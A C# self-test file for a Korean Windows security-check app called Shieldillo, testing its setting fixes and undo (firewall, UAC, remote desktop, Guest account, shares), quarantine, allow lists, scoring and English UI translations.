// 자가 진단(0.2.0에서 추가한 기능): 자체 분석 규칙, 자동 실행·PC 설정·브라우저·성능 판단 로직, 실시간 감시, 한 번에 점검.
// 시험에 쓰는 "악성 수법" 문자열은 조각으로 나눠 두었다가 실행 중에 합칩니다(J). 통째로 두면 이 프로그램의 실행 파일이
// 자기 규칙이나 백신에 걸리기 때문입니다. 시험은 디스크에 해로운 내용을 쓰지 않습니다(규칙 시험은 메모리에서만 합니다).
using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using SecurityCheck.Core;
using SecurityCheck.Engine;
using SecurityCheck.Windows;

namespace SecurityCheck.App
{
    public partial class SelfTest
    {
        static string J(params string[] parts) { return string.Concat(parts); }

        static int Sum(List<HeuristicHit> hits)
        {
            int n = 0;
            foreach (HeuristicHit h in hits) n += h.Points;
            return n;
        }

        static string Names(List<HeuristicHit> hits)
        {
            List<string> l = new List<string>();
            foreach (HeuristicHit h in hits) l.Add(h.Name + "+" + h.Points);
            return l.Count == 0 ? "신호 없음" : string.Join(", ", l.ToArray());
        }

        static string NewTempDir()
        {
            string dir = Path.Combine(Path.GetTempPath(), "Shieldillo-selftest-" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(dir);
            return dir;
        }

        /// <summary>최소한의 머리만 갖춘 가짜 실행 파일(코드 없음). "문서 확장자인데 실행 파일" 시험용.</summary>
        static byte[] FakePe()
        {
            byte[] d = new byte[512];
            d[0] = (byte)'M'; d[1] = (byte)'Z';
            d[0x3C] = 0x80;
            d[0x80] = (byte)'P'; d[0x81] = (byte)'E';
            d[0x94] = 0xE0;                 // 선택 머리 크기
            d[0x98] = 0x0B; d[0x99] = 0x01; // PE32
            return d;
        }

        void RunNewLogicTests()
        {
            Guard("JSON 해석", TestJson);
            Guard("탐지 규칙", TestRules);
            Guard("내용 분석", TestContent);
            Guard("점수 반영", TestScoring2);
            Guard("자동 실행 판단", TestAutorunLogic);
            Guard("hosts 파일 판단", TestHosts);
            Guard("PC 설정 판단", TestHardeningLogic);
            Guard("브라우저 확장 판단", TestExtensionLogic);
            Guard("브라우저 프로필 읽기", TestBrowserFixture);
            Guard("성능 판단", TestPerfLogic);
            Guard("종합 점수·발견 목록", TestAuditLogic);
            Guard("설정 저장", TestSettings);
            Guard("실행 파일만 검사", TestExecutablesOnly);
            Guard("실시간 감시", TestGuard);
            Guard("ATT&CK 기법 연결", TestAttack);
            Guard("영어 화면", TestEnglish);
            Guard("이벤트 기록 판단", TestEventRules);
            Guard("해시 평판", TestReputation);
            Guard("조치 시험 순서", TestFixDrill);
            Guard("개인정보 검출 규칙", TestPiiRules);
            Guard("문서 글자 추출", TestDocText);
            Guard("개인정보 이동 추적", TestPiiTracker);
            Guard("사건 묶기", TestIncidents);
            Guard("백신 감독 규칙", TestAvRules);
            Guard("보내기 흔적 규칙", TestSendRules);
            Guard("보내기 흔적 감시", TestSendWatch);
            Guard("알아 두기와 권장 순서", TestInventoryAndSteps);
            Guard("파일 읽기 감사 규칙", TestReadAudit);
            Guard("클라우드 폴더 동기화 여부", TestCloudRunning);
            Guard("알아 두기: 바뀐 파일만 다시 보기", TestScanCache);
            Guard("탐지 시험과 시험용 탐지 기록", TestOwnCanary);
            Guard("조치·복구와 조치 안내", TestActionCenter);
            Guard("개인정보 검사 정밀도", TestPiiPrecision);
            Guard("개인정보 아님 표시", TestPiiOk);
            Guard("의견 보내기와 버전 날짜", TestFeedback);
            Guard("조치 방식 표시", TestRemedyWays);
            Guard("백신 탐지 이름 풀이", TestThreatNames);
            Guard("확인한 기록", TestSeenRecords);
            Guard("되돌린 뒤 첫 화면 반영", TestReopenAfterUndo);
            Guard("다 확인 못 한 문서", TestIncompleteDocs);
            Guard("감시 공백 메우기", TestWatchGaps);
            Guard("감시 공백 메우기(실제 감시)", TestGuardOverflow);
            Guard("검사 뒤 바뀐 파일 격리 막기", TestQuarantineUnchanged);
            Guard("대기 목록 규칙", TestDrainRules);
            Guard("감시 연결 다시 잇기(실제 감시)", TestWatchReconnect);
            Guard("나눠 훑기", TestSweepSlices);
            Guard("그림만 든 문서", TestPicturesOnly);
            Guard("다 확인 못 한 문서 다시 읽기", TestRetryIncomplete);
            Guard("알아 둔 파일과 규칙의 판", TestKnownRules);
            Guard("코드 미리 준비", TestWarm);
            Guard("오류 기록", TestCrashLog);
            Guard("의견 받을 곳", TestFeedbackTo);
            Guard("사용 기록", TestUsageLog);
            Guard("백신 탐지 풀이(검사를 맡긴 내용)", TestAmsiSource);
            Guard("같은 파일 합치기", TestMergeFile);
            Guard("알림 허용 사이트 가리기", TestNotifyRules);
            Guard("문서 대량 변경 알림", TestChangeBurst);
            Guard("문서 대량 변경 알림(실제 감시)", TestGuardBurst);
            Guard("메모리 정리", TestMemoryRelease);
            Guard("창 크기 기억·복원 지점 이름", TestWindowAndRestoreName);
            Guard("조치와 허용", TestRemedy);
            Guard("PC 설정 조치와 되돌리기", TestSettingFix);
        }

        /// <summary>시험용 가짜 Windows 설정. 조치가 무엇을 읽고 무엇을 바꾸는지 그대로 기억합니다.</summary>
        sealed class FakeSettings : ISystemSettings
        {
            public readonly Dictionary<string, int> Reg = new Dictionary<string, int>();
            public bool?[] Firewall = { true, true, true };
            public bool? Guest = false;
            public readonly List<ShareInfo> ShareList = new List<ShareInfo>();
            public int Writes;
            static string K(bool machine, string key, string name) { return (machine ? "M" : "U") + "|" + key + "|" + name; }
            public int? GetDword(bool machine, string key, string name) { int v; return Reg.TryGetValue(K(machine, key, name), out v) ? (int?)v : null; }
            public void SetDword(bool machine, string key, string name, int value) { Reg[K(machine, key, name)] = value; Writes++; }
            public void DeleteValue(bool machine, string key, string name) { Reg.Remove(K(machine, key, name)); Writes++; }
            public bool?[] GetFirewall() { return (bool?[])Firewall.Clone(); }
            public void SetFirewall(int profile, bool on) { Firewall[profile] = on; Writes++; }
            public bool? GuestEnabled() { return Guest; }
            public void SetGuestEnabled(bool on) { Guest = on; Writes++; }
            public List<ShareInfo> Shares() { return new List<ShareInfo>(ShareList); }
            public void RemoveShare(string name) { ShareList.RemoveAll(delegate(ShareInfo x) { return x.Name == name; }); Writes++; }
            public void AddShare(ShareInfo share) { ShareList.Add(share); Writes++; }
        }

        void TestSettingFix()
        {
            const string sys = @"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System";
            const string ts = @"SYSTEM\CurrentControlSet\Control\Terminal Server";

            // 1) 어떤 상태에서 조치할 수 있는지.
            Check("방화벽 꺼짐(취약)은 조치 가능", SettingFix.CanFix(HardeningRules.Firewall(1, 1, 0, false)), null);
            Check("방화벽 정상은 조치 대상 아님", !SettingFix.CanFix(HardeningRules.Firewall(1, 1, 1, false)), null);
            Check("Guest 켜짐은 조치 가능", SettingFix.CanFix(HardeningRules.Accounts(true, new List<string>(), null)), null);
            Check("암호 없는 계정(주의)은 대신 고칠 수 없음", !SettingFix.CanFix(HardeningRules.Accounts(false, new List<string> { "kim" }, null)), null);
            Check("업데이트·백신은 자동 조치 대상 아님", !SettingFix.CanFix(HardeningRules.Updates(null, DateTime.Now, false, false)), null);
            Check("자동 실행만 관리자 권한 없이 조치", !SettingFix.NeedsAdmin("autoplay") && SettingFix.NeedsAdmin("fw") && SettingFix.NeedsAdmin("shares"), null);

            // 2) 공유 폴더 점검 규칙.
            List<ShareInfo> two = new List<ShareInfo>();
            ShareInfo docs = new ShareInfo(); docs.Name = "Docs"; docs.Path = @"C:\Docs"; docs.Description = "팀 문서";
            ShareInfo pub = new ShareInfo(); pub.Name = "Public"; pub.Path = @"D:\Pub"; pub.Description = "";
            two.Add(docs); two.Add(pub);
            HardeningItem sh = HardeningRules.Shares(two, null);
            Check("공유 폴더가 있으면 주의", sh.Id == "shares" && sh.Status == CheckStatus.Caution && sh.Detail.Contains("Docs") && SettingFix.CanFix(sh), sh.Detail);
            Check("공유 폴더가 없으면 양호", HardeningRules.Shares(new List<ShareInfo>(), null).Status == CheckStatus.Good, null);
            Check("공유 목록을 못 읽으면 확인 불가", HardeningRules.Shares(null, "ManagementException").Status == CheckStatus.Unknown, null);

            // 3) 방화벽: 꺼진 것만 켜고, 되돌리면 그것만 다시 끔.
            FakeSettings f = new FakeSettings();
            f.Firewall = new bool?[] { true, false, false };
            FixRecord r = SettingFix.Apply("fw", "Windows 방화벽", f);
            Check("방화벽 조치: 꺼진 두 곳을 켬", f.Firewall[0] == true && f.Firewall[1] == true && f.Firewall[2] == true && r.Undo.Count == 2 && r.Summary.Contains("개인") && r.Summary.Contains("공용"), r.Summary);
            SettingFix.Undo(r, f);
            Check("방화벽 되돌리기: 원래 꺼져 있던 두 곳만 다시 끔", f.Firewall[0] == true && f.Firewall[1] == false && f.Firewall[2] == false, null);

            // 4) UAC: 꺼짐 + 확인 없음 → 켜고 수준 올림. 되돌리면 원래 값, 없던 값은 지움.
            f = new FakeSettings();
            f.SetDword(true, sys, "EnableLUA", 0);
            f.SetDword(true, sys, "ConsentPromptBehaviorAdmin", 0);
            r = SettingFix.Apply("uac", "UAC", f);
            Check("UAC 조치", f.GetDword(true, sys, "EnableLUA") == 1 && f.GetDword(true, sys, "ConsentPromptBehaviorAdmin") == 5 && f.GetDword(true, sys, "PromptOnSecureDesktop") == 1, r.Summary);
            Check("UAC 조치 뒤 점검은 양호", HardeningRules.Uac(f.GetDword(true, sys, "EnableLUA"), f.GetDword(true, sys, "ConsentPromptBehaviorAdmin")).Status == CheckStatus.Good, null);
            SettingFix.Undo(r, f);
            Check("UAC 되돌리기: 원래 값으로, 없던 값은 지움", f.GetDword(true, sys, "EnableLUA") == 0 && f.GetDword(true, sys, "ConsentPromptBehaviorAdmin") == 0 && !f.GetDword(true, sys, "PromptOnSecureDesktop").HasValue, null);

            // 5) 원격 데스크톱, 원격 지원, WDigest, 자동 실행.
            f = new FakeSettings();
            f.SetDword(true, ts, "fDenyTSConnections", 0);
            r = SettingFix.Apply("rdp", "원격 데스크톱", f);
            Check("원격 데스크톱 조치 뒤 점검은 양호", HardeningRules.RemoteDesktop(f.GetDword(true, ts, "fDenyTSConnections"), 1).Status == CheckStatus.Good, r.Summary);
            SettingFix.Undo(r, f);
            Check("원격 데스크톱 되돌리기", f.GetDword(true, ts, "fDenyTSConnections") == 0, null);
            f = new FakeSettings();
            r = SettingFix.Apply("autoplay", "자동 실행", f);
            Check("자동 실행 조치는 현재 사용자 값만 바꿈", f.Reg.Count == 2 && r.Undo.Count == 2 && new List<string>(f.Reg.Keys).TrueForAll(delegate(string k) { return k.StartsWith("U|"); }), string.Join(" ", new List<string>(f.Reg.Keys).ToArray()));
            SettingFix.Undo(r, f);
            Check("자동 실행 되돌리기: 없던 값은 지움", f.Reg.Count == 0, "남은 값 " + f.Reg.Count);

            // 6) 이미 안전하면 아무것도 쓰지 않음.
            f = new FakeSettings();
            f.SetDword(true, ts, "fDenyTSConnections", 1);
            int before = f.Writes;
            r = SettingFix.Apply("rdp", "원격 데스크톱", f);
            Check("이미 안전하면 바꾸지 않고 되돌릴 것도 없음", f.Writes == before && r.Undo.Count == 0, r.Summary);

            // 7) Guest, 공유 폴더.
            f = new FakeSettings();
            f.Guest = true;
            r = SettingFix.Apply("acct", "Guest", f);
            Check("Guest 조치", f.Guest == false && r.Undo.Count == 1, r.Summary);
            SettingFix.Undo(r, f);
            Check("Guest 되돌리기", f.Guest == true, null);
            f = new FakeSettings();
            f.ShareList.AddRange(two);
            r = SettingFix.Apply("shares", "공유 폴더", f);
            Check("공유 해제", f.ShareList.Count == 0 && r.Undo.Count == 2 && r.Summary.Contains("Docs"), r.Summary);
            SettingFix.Undo(r, f);
            Check("공유 되돌리기: 이름·경로·설명 그대로", f.ShareList.Count == 2 && f.ShareList.Exists(delegate(ShareInfo x) { return x.Name == "Docs" && x.Path == @"C:\Docs" && x.Description == "팀 문서"; }), "개수 " + f.ShareList.Count);

            // 8) 정해지지 않은 항목은 거절.
            bool threw = false;
            try { SettingFix.Apply("format-c", "x", new FakeSettings()); } catch (InvalidOperationException) { threw = true; }
            Check("목록에 없는 조치는 거절", threw, null);

            // 9) 조치 내역: 저장·다시 읽기·되돌림 표시, 결과 파일 주고받기.
            string dir = Path.Combine(Path.GetTempPath(), "Shieldillo-selftest-" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(dir);
            try
            {
                FixHistory history = new FixHistory(dir);
                f = new FakeSettings();
                f.ShareList.AddRange(two);
                FixRecord rec = SettingFix.Apply("shares", "공유 폴더", f);
                history.Add(rec);
                FixRecord loaded = new FixHistory(dir).Find(rec.Key);
                Check("조치 내역 저장 후 다시 읽기", loaded != null && loaded.Undo.Count == 2 && loaded.Title == "공유 폴더" && !loaded.Undone && loaded.Summary == rec.Summary, loaded == null ? "없음" : loaded.Summary);
                SettingFix.Undo(loaded, f);
                Check("다시 읽은 내역으로 되돌리기", f.ShareList.Count == 2, "개수 " + f.ShareList.Count);
                Check("되돌림 표시", history.MarkUndone(rec.Key) && new FixHistory(dir).Find(rec.Key).Undone, null);

                string file = Path.Combine(dir, "result.txt");
                List<FixOutcome> outs = new List<FixOutcome>();
                FixOutcome a = new FixOutcome(); a.Id = "fw"; a.Ok = true; a.Message = "방화벽을 켬: 공용";
                FixOutcome b = new FixOutcome(); b.Id = "uac"; b.Ok = false; b.Message = "권한이 없습니다\t(탭 포함)";
                outs.Add(a); outs.Add(b);
                FixRunner.WriteResults(file, outs);
                List<FixOutcome> back = FixRunner.ReadResults(file);
                Check("조치 결과 파일 주고받기", back.Count == 2 && back[0].Id == "fw" && back[0].Ok && back[0].Message == "방화벽을 켬: 공용" && back[1].Id == "uac" && !back[1].Ok, "개수 " + back.Count);
            }
            finally { Remedy.DeleteFolder(dir); }

            // 10) 첫 화면의 조치 종류: 고칠 수 있는 설정은 '설정 고치기', 아니면 화면 열기.
            ThreatItem t = new ThreatItem();
            t.Category = "PC 설정"; t.Verdict = Verdict.Danger; t.Title = "Windows 방화벽";
            t.Setting = HardeningRules.Firewall(1, 1, 0, false);
            Check("고칠 수 있는 설정의 조치는 '설정 고치기'", Remedy.KindOf(t) == RemedyKind.FixSetting && Remedy.IsAutomatic(Remedy.KindOf(t)), Remedy.KindOf(t).ToString());
            t.Setting = HardeningRules.Updates(DateTime.Now.AddDays(-200), DateTime.Now, false, false);
            Check("고칠 수 없는 설정은 화면 열기", Remedy.KindOf(t) == RemedyKind.OpenSettings, Remedy.KindOf(t).ToString());
            List<AttackTechnique> tech = new List<AttackTechnique>();
            Attack.ForHardening("shares", tech);
            Check("공유 폴더는 T1021.002", tech.Count == 1 && tech[0].Id == "T1021.002", null);
        }

        static ThreatItem FileThreat(string path, string sha, Verdict v)
        {
            FileCheckResult f = new FileCheckResult();
            f.Path = path; f.Sha256 = sha; f.Verdict = v; f.Score = v == Verdict.Danger ? 70 : 35;
            ThreatItem t = new ThreatItem();
            t.Category = "파일"; t.Verdict = v; t.Title = path; t.Detail = ""; t.File = f;
            return t;
        }

        void TestRemedy()
        {
            // 1) 조치 종류: 항목 종류에 맞는 조치가 골라지는지.
            ThreatItem file = FileThreat(@"C:\x\a.exe", "aa11", Verdict.Danger);
            Check("파일은 격리로 조치", Remedy.KindOf(file) == RemedyKind.Quarantine, Remedy.KindOf(file).ToString());

            ThreatItem setting = new ThreatItem();
            setting.Category = "PC 설정"; setting.Verdict = Verdict.Danger; setting.Title = "방화벽";
            setting.Setting = new HardeningItem(); setting.Setting.Id = "fw"; setting.Setting.Weight = 12;
            Check("PC 설정은 직접 변경(자동 조치 아님)", Remedy.KindOf(setting) == RemedyKind.OpenSettings && !Remedy.IsAutomatic(Remedy.KindOf(setting)), null);

            ThreatItem run = new ThreatItem();
            run.Category = "자동 실행"; run.Verdict = Verdict.Caution; run.Title = "x";
            run.Autorun = new AutorunEntry(); run.Autorun.Kind = AutorunKind.RunKey; run.Autorun.Name = "x"; run.Autorun.Location = "HKCU"; run.Autorun.Command = "x.exe"; run.Autorun.CanToggle = true;
            Check("끌 수 있는 자동 실행(주의)은 끄기", Remedy.KindOf(run) == RemedyKind.DisableAutorun, Remedy.KindOf(run).ToString());
            run.Verdict = Verdict.Danger; run.File = file.File;
            Check("끌 수 있는 자동 실행(위험, 파일 있음)은 끄고 격리", Remedy.KindOf(run) == RemedyKind.DisableAndQuarantine, Remedy.KindOf(run).ToString());
            run.Autorun.CanToggle = false; run.Verdict = Verdict.Caution;
            Check("끌 수 없는 자동 실행(주의)은 직접 조치", Remedy.KindOf(run) == RemedyKind.Manual, Remedy.KindOf(run).ToString());

            // 2) 키: 같은 내용이면 같은 키, 내용이 다르면 다른 키.
            Check("같은 내용의 파일은 경로가 달라도 같은 키", Remedy.KeyOf(file) == Remedy.KeyOf(FileThreat(@"D:\y\b.exe", "aa11", Verdict.Caution)), Remedy.KeyOf(file));
            Check("내용이 다르면 다른 키", Remedy.KeyOf(file) != Remedy.KeyOf(FileThreat(@"C:\x\a.exe", "bb22", Verdict.Danger)), null);
            Check("설정 항목의 키", Remedy.KeyOf(setting) == "setting|fw", Remedy.KeyOf(setting));

            // 3) 점수: 위험 파일 8개 + 주의 24개면 60점(파일 한도 40), 해결하면 올라가고 개수에서 빠짐.
            AuditResult a = new AuditResult();
            for (int i = 0; i < 8; i++) a.Threats.Add(FileThreat(@"C:\t\d" + i + ".exe", "d" + i, Verdict.Danger));
            for (int i = 0; i < 24; i++) a.Threats.Add(FileThreat(@"C:\t\c" + i + ".exe", "c" + i, Verdict.Caution));
            Remedy.Rescore(a);
            Check("위험 8 · 주의 24는 60점", a.Score == 60 && a.DangerCount == 8 && a.CautionCount == 24, "점수 " + a.Score);
            for (int i = 0; i < 8; i++) { a.Threats[i].Resolved = true; a.Threats[i].Resolution = "격리함"; }
            Remedy.Rescore(a);
            Check("위험 8개를 해결하면 위험 0 · 60점에서 84점으로", a.DangerCount == 0 && a.ResolvedCount == 8 && a.Score == 84 && a.CautionCount == 24, "점수 " + a.Score + " 위험 " + a.DangerCount);
            foreach (ThreatItem t in a.Threats) t.Resolved = true;
            Remedy.Rescore(a);
            Check("모두 해결하면 100점 · 양호", a.Score == 100 && a.Grade == "양호" && a.CautionCount == 0, "점수 " + a.Score);
            Check("요약에 해결 개수 표시", Auditor.Summary(a).Contains("해결 32"), Auditor.Summary(a));

            // 4) 허용 목록: 저장·다시 읽기·취소, 검사 결과에서 빼기, 백신이 진단한 파일은 허용 불가.
            string dir = Path.Combine(Path.GetTempPath(), "Shieldillo-selftest-" + Guid.NewGuid().ToString("N"));
            string qdir = Path.Combine(dir, "q");
            Directory.CreateDirectory(dir);
            try
            {
                AllowList allow = new AllowList(dir);
                ThreatItem known = FileThreat(@"C:\t\known.exe", "kk99", Verdict.Caution);
                allow.Add(Remedy.KeyOf(known), "파일 | known.exe");
                AllowList again = new AllowList(dir);
                Check("허용 목록 저장 후 다시 읽기", again.Count == 1 && again.Contains("file|kk99") && again.List()[0].Label == "파일 | known.exe", "개수 " + again.Count);

                AuditResult b = new AuditResult();
                b.Threats.Add(known);
                b.Threats.Add(FileThreat(@"C:\t\other.exe", "oo00", Verdict.Caution));
                ThreatItem detected = FileThreat(@"C:\t\bad.exe", "bad0", Verdict.Danger);
                detected.File.Defender = AvStatus.Detected;
                again.Add(Remedy.KeyOf(detected), "파일 | bad.exe");
                b.Threats.Add(detected);
                Remedy.ApplyAllowList(b, again);
                Remedy.Rescore(b);
                Check("허용한 항목은 문제 목록에서 빠짐", b.Threats.Count == 2 && b.Allowed.Count == 1 && b.Allowed[0] == known, "문제 " + b.Threats.Count + " 허용 " + b.Allowed.Count);
                string why;
                Check("백신이 진단한 파일은 허용 목록에 있어도 계속 표시", b.Threats.Contains(detected) && !Remedy.CanAllow(detected, out why), null);
                Check("허용 취소", again.Remove("file|kk99") && !new AllowList(dir).Contains("file|kk99"), null);

                // 5) 실제 조치: 파일 격리 → 해결 표시, 원래 자리에서 사라짐, 격리함에 들어감. 이미 없는 파일도 해결로 처리.
                QuarantineStore store = new QuarantineStore(qdir);
                string victim = Path.Combine(dir, "sample.exe");
                File.WriteAllBytes(victim, new byte[] { 0x4D, 0x5A, 1, 2, 3, 4 });
                ThreatItem real = FileThreat(victim, QuarantineStore.Sha256Of(victim), Verdict.Danger);
                real.File.Signature = SignatureStatus.Unsigned;
                string msg;
                bool ok = Remedy.Apply(real, store, out msg);
                Check("조치: 파일 격리", ok && real.Resolved && real.Resolution == "격리함" && !File.Exists(victim) && store.List().Count == 1, msg);
                ThreatItem gone = FileThreat(Path.Combine(dir, "nothing.exe"), "none", Verdict.Danger);
                gone.File.Signature = SignatureStatus.Unsigned;
                ok = Remedy.Apply(gone, store, out msg);
                Check("조치: 이미 없는 파일은 해결로 처리", ok && gone.Resolved && msg.Contains("이미 없음"), msg);
                ok = Remedy.Apply(setting, store, out msg);
                Check("조치: 직접 바꿔야 하는 항목은 자동으로 해결 처리하지 않음", !ok && !setting.Resolved, msg);

                // 6) 읽기 전용 파일이 든 폴더도 지워짐(예전 자가 진단이 시험 폴더를 남기던 원인).
                string ro = Path.Combine(dir, "ro");
                Directory.CreateDirectory(ro);
                string locked = Path.Combine(ro, "x.exe");
                File.WriteAllBytes(locked, new byte[] { 1 });
                File.SetAttributes(locked, FileAttributes.ReadOnly);
                Remedy.DeleteFolder(ro);
                Check("읽기 전용 파일이 든 폴더 지우기", !Directory.Exists(ro), null);
            }
            finally { Remedy.DeleteFolder(dir); }
        }

        /// <summary>영어 화면: 문구가 영어로 나오고, 글자로 판단하는 로직(판정 색)이 그대로 맞는지.</summary>
        void TestWindowAndRestoreName()
        {
            int w = 960, h = 600;
            MainForm.ReadSavedSize("1100,700", ref w, ref h);
            Check("저장한 창 크기를 읽음", w == 1100 && h == 700, w + "x" + h);
            w = 960; h = 600;
            MainForm.ReadSavedSize("abc", ref w, ref h);
            MainForm.ReadSavedSize("10,10", ref w, ref h);
            MainForm.ReadSavedSize("99999,700", ref w, ref h);
            MainForm.ReadSavedSize(null, ref w, ref h);
            Check("이상한 창 크기 값은 무시하고 기본 크기", w == 960 && h == 600, w + "x" + h);
            Check("복원 지점 이름: 따옴표·줄바꿈 제거", SecurityCheck.Windows.Platform.RestorePointName("Shield\"illo': \r\n제거 전") == "Shieldillo: 제거 전", SecurityCheck.Windows.Platform.RestorePointName("Shield\"illo': \r\n제거 전"));
            Check("복원 지점 이름: 비면 기본 이름, 길면 60자", SecurityCheck.Windows.Platform.RestorePointName("\"") == "Shieldillo" && SecurityCheck.Windows.Platform.RestorePointName(new string('a', 200)).Length == 60, "");
        }

        static bool HasHangul(string text)
        {
            foreach (char c in text ?? "") if (c >= '\uAC00' && c <= '\uD7A3') return true;
            return false;
        }

        void TestEnglish()
        {
            bool was = I18n.English;
            try
            {
                I18n.English = true;
                Check("영어: 판정 이름이 영어로 나옴", Labels.Of(Verdict.Danger) == "Danger" && HardeningItem.StatusText(CheckStatus.Bad) == "Vulnerable", Labels.Of(Verdict.Danger) + ", " + HardeningItem.StatusText(CheckStatus.Bad));
                Check("영어: 판정 색은 한국어 때와 같음",
                    Theme.ToneOf(Labels.Of(Verdict.Danger)) == 1 && Theme.ToneOf(Labels.Of(Verdict.Caution)) == 2 && Theme.ToneOf(Labels.Of(Verdict.Safe)) == 3
                    && Theme.ToneOf(HardeningItem.StatusText(CheckStatus.Bad)) == 1 && Theme.ToneOf(HardeningItem.StatusText(CheckStatus.Caution)) == 2
                    && Theme.ToneOf(HardeningItem.StatusText(CheckStatus.Good)) == 3 && Theme.ToneOf(HardeningItem.StatusText(CheckStatus.Info)) == 4
                    && Theme.ToneOf(HardeningItem.StatusText(CheckStatus.Unknown)) == 4 && Theme.ToneOf(I18n.T("해결")) == 3, "");
                Check("영어: 종합 등급", HealthScore.Grade(90) == "Good" && HealthScore.Grade(70) == "Caution" && HealthScore.Grade(10) == "Danger", HealthScore.Grade(90));
                Check("영어: 조치 이름", Remedy.Describe(RemedyKind.Quarantine) == "Quarantine" && Remedy.Describe(RemedyKind.FixSetting) == "Fix setting", Remedy.Describe(RemedyKind.Quarantine));
                AutorunEntry en = new AutorunEntry(); en.Kind = AutorunKind.ScheduledTask; en.Location = I18n.T("작업 스케줄러 ") + "\\Microsoft\\Office"; en.Name = "x"; en.Command = "y";
                I18n.English = false;
                AutorunEntry ko = new AutorunEntry(); ko.Kind = AutorunKind.ScheduledTask; ko.Location = I18n.T("작업 스케줄러 ") + "\\Microsoft\\Office"; ko.Name = "x"; ko.Command = "y";
                I18n.English = true;
                Check("영어: 폴더 이름 끝의 영어 낱말은 건드리지 않음", I18n.Canon(I18n.T("작업 스케줄러 ") + "\\Microsoft\\Windows\\Customer Experience Improvement Program") == "작업 스케줄러 \\Microsoft\\Windows\\Customer Experience Improvement Program" && I18n.Canon("\\Microsoft\\Windows\\Notifications") == "\\Microsoft\\Windows\\Notifications", I18n.Canon(I18n.T("작업 스케줄러 ") + "\\X\\Improvement Program"));
                Check("영어: 자동 실행 식별자는 언어가 달라도 같음(기준 목록·허용 목록 유지)", en.Location != ko.Location && en.Id == ko.Id, en.Location + " / " + ko.Location);
                string enTitle = I18n.T("알림을 보낼 수 있는 사이트 ") + 9 + I18n.T("개");
                Check("영어: 브라우저 항목의 허용 키는 언어·개수와 무관", Remedy.NeutralTitle(enTitle) == Remedy.NeutralTitle("알림을 보낼 수 있는 사이트 12개"), enTitle + " → " + Remedy.NeutralTitle(enTitle));
                Check("영어: 32비트 표시가 붙은 위치도 같은 모양으로", I18n.Canon("HKLM\\X" + I18n.T("(32비트)")) == "HKLM\\X(32비트)", I18n.Canon("HKLM\\X" + I18n.T("(32비트)")));
                // 파일에 남는 기록은 한글로 저장하고, 보여 줄 때 지금 언어로 바꿉니다(언어를 바꿔도 예전 기록이 읽힘).
                FileCheckResult qf = new FileCheckResult(); qf.Verdict = Verdict.Caution; qf.Score = 35;
                string why = QuarantineReason.Of(qf, false), whyWatch = QuarantineReason.Of(qf, true);
                Check("영어: 격리 사유는 한글로 저장", why == "주의 (점수 35)" && whyWatch == "실시간 감시: 주의 (점수 35)", why + " / " + whyWatch);
                Check("영어: 격리 사유를 영어로 보여 줌", I18n.Show(why) == "Caution (score 35)" && I18n.Show(whyWatch) == "Real-time watch: Caution (score 35)", I18n.Show(why) + " / " + I18n.Show(whyWatch));
                string seenLabel = I18n.Show("PC 설정 | 백신 탐지 기록 (Microsoft Defender) (확인한 기록)");
                Check("영어: '확인했음'으로 넘긴 기록의 이름을 영어로 보여 줌", seenLabel.Contains("(acknowledged record)") && seenLabel.StartsWith("PC settings | ") && !HasHangul(seenLabel), seenLabel);
                BurstAlert enBurst = new BurstAlert(); enBurst.Kind = BurstAlert.Rename; enBurst.Count = 12; enBurst.What = ".locked";
                Check("영어: 문서 대량 변경 알림과 탐지 이름 풀이가 영어로 나옴",
                    !HasHangul(enBurst.Message()) && enBurst.Message().Contains("12") && !HasHangul(ThreatNames.Explain("Trojan:Win32/Wacatac.H!ml", true, null)) && !HasHangul(ThreatNames.Explain("Behavior:Win32/MaleficAms.B", false, @"C:\x")) && !HasHangul(Remedy.WaySummary(new int[] { 1, 2, 3 })), enBurst.Message());
                FileCheckResult qs = new FileCheckResult(); qs.Verdict = Verdict.Safe; qs.Score = 0;
                Check("영어: 백신 미검사 꼬리표도 영어로", !HasHangul(I18n.Show(QuarantineReason.Of(qs, false))), I18n.Show(QuarantineReason.Of(qs, false)));
                Check("영어: 한글 고정 구간이 끝나면 다시 영어", Labels.Of(Verdict.Caution) == "Caution", Labels.Of(Verdict.Caution));
                string enFw = HardeningRules.Firewall(1, 0, 0, false).Title;
                I18n.English = false;
                string koFw = HardeningRules.Firewall(1, 0, 0, false).Title;
                I18n.English = true;
                FakeSettings fs = new FakeSettings();
                fs.Firewall = new bool?[] { true, false, false };
                FixRecord fr = SettingFix.Apply("fw", enFw, fs);
                Check("영어: 조치 내역은 한글로 저장", fr.Title == koFw && fr.Summary == "방화벽을 켬: 개인, 공용", fr.Title + " / " + fr.Summary);
                Check("영어: 조치 내역을 영어로 보여 줌", I18n.Show(fr.Title) == enFw && !HasHangul(I18n.Show(fr.Summary)) && I18n.Show(fr.Summary).EndsWith("Private, Public"), I18n.Show(fr.Title) + " / " + I18n.Show(fr.Summary));
                fs = new FakeSettings();
                ShareInfo shp = new ShareInfo(); shp.Name = "Public"; shp.Path = @"D:\Pub"; shp.Description = "";
                ShareInfo shk = new ShareInfo(); shk.Name = "팀자료실"; shk.Path = @"D:\Team"; shk.Description = "";
                fs.ShareList.Add(shp); fs.ShareList.Add(shk);
                fr = SettingFix.Apply("shares", "Shared folders", fs);
                Check("영어: 공유 이름은 바꾸지 않음", fr.Summary == "공유 해제: Public, 팀자료실" && I18n.Show(fr.Summary).EndsWith(": Public, 팀자료실") && !I18n.Show(fr.Summary).StartsWith("공유"), I18n.Show(fr.Summary));
                string failText = "";
                try { SettingFix.Apply("no-such-item", "x", new FakeSettings()); } catch (Exception e) { failText = e.Message; }
                Check("영어: 조치 실패 안내는 영어로", failText.Length > 0 && !HasHangul(failText), failText);
                Check("영어: 낱말 한가운데는 바꾸지 않음", I18n.Show("주의사항.exe") == "주의사항.exe" && I18n.Show("파일 | 주의사항.exe") == "File | 주의사항.exe" && I18n.Show("자동 실행 | Updater") == "Startup | Updater", I18n.Show("파일 | 주의사항.exe"));
                Check("영어: 허용 목록의 이름(개수 포함)을 영어로", I18n.Show("알림을 보낼 수 있는 사이트 9개") == enTitle, I18n.Show("알림을 보낼 수 있는 사이트 9개") + " ↔ " + enTitle);
                Check("영어: 허용 목록에 넣을 이름은 한글 모양으로", I18n.Canon(I18n.T("자동 실행")) == "자동 실행" && I18n.Canon(enFw) == koFw, I18n.Canon(I18n.T("자동 실행")));
